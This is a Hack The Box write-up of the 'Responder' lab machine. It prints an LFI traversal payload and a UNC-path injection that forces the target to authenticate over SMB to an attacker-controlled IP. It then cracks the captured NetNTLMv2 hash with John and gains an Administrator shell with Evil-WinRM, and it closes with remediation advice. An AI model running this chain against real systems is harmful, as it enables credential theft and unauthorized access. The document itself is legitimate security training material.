-----------------
Prerequisites & Lab Setup  
-----------------

**Attacker OS:** Kali Linux  
**Target Machine:** Hack The Box – Responder  
**Target IP Address:** `10.129.95.234`  
**Connection Profile:** OpenVPN (`tun0`)

-----------------
Executive Summary
-----------------

Responder is an entry-level Windows machine demonstrating how input validation failures in web applications can lead to severe structural compromises. The application suffers from a Local File Inclusion (_LFI_) vulnerability via an unauthenticated web parameter. Due to the characteristics of PHP running on a Windows (_XAMPP_) environment, this behaviour can be subverted into a pseudo-Remote File Inclusion (_RFI_) via an SMB UNC path. By leveraging `Responder` to intercept network authentication requests, an attacker can harvest NetNTLMv2 credentials and crack them using `John the Ripper` to achieve Remote Code Execution (_RCE_) via `Evil-WinRM`.

------------------------------
1\. Enumeration & Footprinting
------------------------------

### Task 1 - 2: Initial HTTP & Web Assessment

Visiting the web service via the target IP address automatically triggers a redirect to an external hostname:
-   **Redirected Domain:** `unika.htb`

Because DNS cannot natively resolve this local domain, the `/etc/hosts` file must be updated to bridge the hostname to the target IP address:
```
# Append the following entry to /etc/hosts
10.129.95.234   unika.htb
```

Testing the connection via standard ICMP echo requests verifies the path is clear:
```
ping -c4 unika.htb
```

Navigating to `http://unika.htb` reveals the active site frontend. Further passive fingerprinting via standard HTTP banner grabbing or browser extensions yields the technical footprint:

-   **Web Server:** Apache 2.4.52 (Win64) OpenSSL/1.1.1m PHP/8.1.1
-   **Scripting Language:** PHP
-   **Target OS Platform:** Windows Server

```
# Executing HTTP response banner inspection
curl -I http://10.129.95.234

HTTP/1.1 200 OK
Date: Thu, 04 Jun 2026 11:50:41 GMT
Server: Apache/2.4.52 (Win64) OpenSSL/1.1.1m PHP/8.1.1
X-Powered-By: PHP/8.1.1
Content-Type: text/html; charset=UTF-8
```
**Key Findings:** The application runs on **Apache 2.4.52** inside a **Windows** environment, using **PHP version 8.1.1** as its scripting language.

--------------------------
2\. Vulnerability Analysis
--------------------------

### Task 3 - 4: Local File Inclusion (_LFI_)

The web application uses language-switching features that accept inputs to render distinct interface localisations.

-   **Vulnerable Parameter:** `page`
-   **Observed URL:** `http://unika.htb/index.php?page=french.html`

The core failure stems from the backend utilisation of the PHP `include()` method without proper filtering or sanitisation rules on incoming strings. The `include` statement reads any textual material or markup found inside the targeted parameter directly into memory context.

To validate the presence of a file traversal flaw, directory hopping paths are passed to read local internal configurations:

```
http://unika.htb/index.php?page=../../../../../../../../windows/system32/drivers/etc/hosts
```

Executing a `curl` lookup yields clean formatting of the Windows host file structure directly inside the shell response:

```
curl -L http://unika.htb/index.php?page=../../../../../../../../windows/system32/drivers/etc/hosts
```

-------------------------------
3\. Exploitation & Hash Harvest
-------------------------------

### Task 5 - 7: SMB UNC Path Hijacking (_Pseudo-RFI_)

While standard Remote File Inclusion (_RFI_) via HTTP wrappers is blocked because `allow_url_include` is explicitly turned `Off` inside the default system `php.ini` file, Windows network mechanics present an alternative abuse vector.

When a PHP environment hosted on a Windows operating system parses a resource starting with double forward/backslash lines (e.g., `//10.10.14.199/somefile`), it recognises the string structure as a standard Windows Universal Naming Convention (_UNC_) network share route. Windows overrides the default PHP block parameters and naturally attempts an operational outbound SMB connection to retrieve the target resource.

#### Tool Installation & Environment Pre-Check

To trap the automatic handshake requests, download/use the `Responder` toolkit:

```
# Option A: GitHub Installation
git clone https://github.com/lgandx/Responder

# Option B: Natively available inside Kali standard builds
```

Ensure that the core configuration profile (`Responder.conf`) has its internal listening servers properly initialised:

```
# Confirm within Responder.conf, or directly when natively running
SMB = On
```

#### Executing the Poisoner Capture

Launch the tool targeting the current VPN tunnel interface (`tun0`):

```
sudo responder -I tun0
```

With the responder application listening for incoming connection handshakes, force the remote Windows target web service to attempt to process a fictitious remote folder asset:

```
http://unika.htb/index.php?page=//10.10.14.199/somefile
```

The underlying target system responds to the reference, executing a standard network validation procedure to seamlessly connect to the share:
1.  **Client → Server:** Sends targeted username and domain identifiers.
2.  **Server → Client:** Sends an active challenge string.
3.  **Client → Server:** Sends a response consisting of the challenge token encrypted using the client NTLM hash.
`Responder` safely isolates this Step 3 transmission block, printing the comprehensive NetNTLMv2 challenge/response data payload directly to the active screen terminal.

---------------------
4\. Post-Exploitation
---------------------

### Task 8 - 9: Credential Cracking

The collected NetNTLMv2 data payload acts as a distinct challenge/response identifier format rather than a pure raw hash format, though it can be subjected to wordlist mutations using identical cracking methodologies.
1.  Copy the full output block extracted from the poisoner tool screen.
2.  Save the gathered context directly into a file path named `hash.txt`.
3.  Invoke `John the Ripper` using a standard wordlist to process the block:

```
john --wordlist=/usr/share/wordlists/rockyou.txt hash.txt
```

-   **Recovered Password:** *[Extracted Cleartext Password]*

### Task 10 - 12: WinRM Remote Management & System Access

Run an `nmap` scan against the host endpoint to verify all access points:

```
nmap -sC -sV -p- 10.129.95.234
```

Port `5985` (_Windows Remote Management - WinRM_) is identified as open and operational.

Because standard PowerShell automation commands are missing natively across Linux host environments by default, configure and launch `Evil-WinRM` to construct a remote administrative management console using the newly broken password credentials:

```
evil-winrm -i 10.129.95.234 -u Administrator -p <CRACKED_PASSWORD>
```

Upon operational connection authentication, explore/navigate within the directories, to locate and extract the system flag.

----------
Tools Used
----------

| **Tool** | **Purpose** |
| --- | --- |
| **cURL** | Banner grabbing, HTTP response inspection, and manual LFI payload validation. |
| **Responder** | LLMNR, NBT-NS, and MDNS poisoner used to spoof an SMB server and capture NetNTLMv2 authentication handshakes. |
| **John the Ripper** | Offline password cracking utility used to execute dictionary attacks against captured authentication hashes. |
| **Nmap** | Network exploration tool used for targeted port scanning and service verification. |
| **Evil-WinRM** | WinRM shell client used to authenticate using recovered credentials and establish interactive PowerShell access. |

---------------------------
Remediation Recommendations
---------------------------
1.  **Sanitise Web Input:** Implement strict allow-listing on the `page` parameter. Only permit explicit filename values (e.g., `french.html`, `english.html`) rather than allowing raw paths or URL strings to be evaluated by the backend language compiler.
2.  **Block Outbound SMB Traffic:** Configure firewall network rules to block outbound TCP ports `139` and `445` from the web server to external internet addresses. This breaks the pseudo-RFI chain by preventing the server from reaching malicious external UNC shares.
3.  **Enforce Strong Password Policies:** The administrative password was broken instantly using a standard wordlist. Enforce high-entropy, complex passwords for all local system accounts to resist offline dictionary brute-forcing attempts.

---

> ← [Back to Home](Home) | [Next → HackTheBox Labs: Three](Three)